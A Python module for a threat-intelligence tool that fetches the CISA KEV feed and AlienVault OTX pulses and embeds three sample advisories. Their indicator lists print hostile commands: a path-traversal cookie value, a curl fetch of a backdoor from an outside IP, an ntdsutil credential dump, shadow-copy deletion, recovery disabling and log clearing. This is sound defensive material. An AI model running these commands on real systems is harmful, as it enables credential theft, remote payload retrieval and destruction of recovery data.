import os
from typing import Any, Dict
import requests


CISA_KEV_URL = (
    "https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json"
)

SAMPLE_ADVISORIES: Dict[str, Dict[str, Any]] = {
    "CVE-2024-3400 — PAN-OS GlobalProtect Command Injection": {
        "source": "Sample Threat Advisory (CISA KEV / Unit 42)",
        "cve_id": "CVE-2024-3400",
        "title": "Palo Alto Networks PAN-OS GlobalProtect Arbitrary File Creation & Command Injection",
        "published": "2024-04-12",
        "ransomware_use": "Unknown",
        "summary": (
            "Unauthenticated attackers exploit a command injection vulnerability in the "
            "GlobalProtect gateway feature of PAN-OS to execute arbitrary code with root "
            "privileges. Threat actors create a zero-byte file via a crafted SESSID cookie "
            "containing path traversal (../../../opt/panlogs/tmp/device_telemetry/minute/), "
            "then trigger cron-based telemetry execution to pull a Python backdoor (UPSTYLE) "
            "using curl/wget and modify /var/appweb/sslvpndocs/global-protect/portal/images/."
        ),
        "observed_iocs": [
            "SESSID=/../../../opt/panlogs/tmp/device_telemetry/minute/",
            "curl -k http://144.172.79.92/policy",
            "/var/appweb/sslvpndocs/global-protect/portal/images/bootstrap.min.css",
            "python3 -c",
        ],
    },
    "Volt Typhoon — Living-off-the-Land (LOTL) Credential Dumping via NTDS": {
        "source": "Sample Threat Advisory (CISA AA23-144A)",
        "cve_id": "N/A (Post-Exploitation TTP)",
        "title": "Volt Typhoon Living-off-the-Land Active Directory Reconnaissance & NTDS.dit Extraction",
        "published": "2024-02-07",
        "ransomware_use": "No (Nation-State Espionage)",
        "summary": (
            "Adversaries rely almost exclusively on built-in Windows binaries (LOLBins) to "
            "blend into normal admin activity. Observed commands include spawning cmd.exe or "
            "powershell.exe to run ntdsutil.exe ('ac i ntds', 'ifm', 'create full') to dump "
            "Active Directory credentials, creating port proxies via 'netsh interface portproxy "
            "add v4tov4', and staging archives using 7z or makecab in C:\\Windows\\Temp."
        ),
        "observed_iocs": [
            'ntdsutil.exe "ac i ntds" "ifm" "create full C:\\Windows\\Temp\\Pro"',
            "netsh interface portproxy add v4tov4 listenport=50100",
            "wmic process call create",
            "vssadmin create shadow /for=C:",
        ],
    },
    "BlackCat / ALPHV — Shadow Copy Deletion & Ransomware Pre-Encryption": {
        "source": "Sample Threat Advisory (DFIR Report)",
        "cve_id": "N/A (Ransomware TTP)",
        "title": "Pre-Encryption Defense Evasion via Shadow Copy Deletion & Recovery Disabling",
        "published": "2024-03-19",
        "ransomware_use": "Known",
        "summary": (
            "Prior to deploying file encryption payloads across domain-joined Windows servers, "
            "operators execute rapid defense-evasion commands to prevent system recovery. "
            "Key indicators include deleting Volume Shadow Copies via vssadmin.exe or wmic.exe, "
            "disabling Windows boot recovery via bcdedit.exe, and clearing Windows Security and "
            "System event logs with wevtutil.exe."
        ),
        "observed_iocs": [
            "vssadmin.exe delete shadows /all /quiet",
            "wmic.exe shadowcopy delete",
            "bcdedit.exe /set {default} recoveryenabled No",
            "wevtutil.exe cl Security",
        ],
    },
}


def fetch_cisa_kev(limit: int = 40) -> Dict[str, Any]:
    """Fetches the latest Known Exploited Vulnerabilities directly from CISA (no API key required)."""
    try:
        resp = requests.get(CISA_KEV_URL, timeout=12)
        if resp.status_code != 200:
            return {"status": "error", "reason": f"HTTP {resp.status_code}", "items": []}

        data = resp.json()
        vulns = data.get("vulnerabilities", [])
        vulns_sorted = sorted(vulns, key=lambda v: v.get("dateAdded", ""), reverse=True)
        return {
            "status": "ok",
            "catalog_version": data.get("catalogVersion", "Unknown"),
            "total_count": len(vulns),
            "items": vulns_sorted[:limit],
        }
    except requests.RequestException as exc:
        return {"status": "error", "reason": str(exc), "items": []}


def fetch_otx_pulses(query: str = "ransomware", limit: int = 10) -> Dict[str, Any]:
    """Optionally fetches AlienVault OTX threat pulses if OTX_API_KEY is configured."""
    api_key = os.getenv("OTX_API_KEY", "").strip()
    if not api_key or api_key == "your_otx_api_key_here":
        return {"status": "skipped", "reason": "OTX_API_KEY not set in .env", "items": []}

    url = f"https://otx.alienvault.com/api/v1/search/pulses?q={query}&limit={limit}"
    headers = {"X-OTX-API-KEY": api_key}
    try:
        resp = requests.get(url, headers=headers, timeout=10)
        if resp.status_code == 200:
            results = resp.json().get("results", [])
            return {"status": "ok", "items": results}
        return {"status": "error", "reason": f"HTTP {resp.status_code}", "items": []}
    except requests.RequestException as exc:
        return {"status": "error", "reason": str(exc), "items": []}
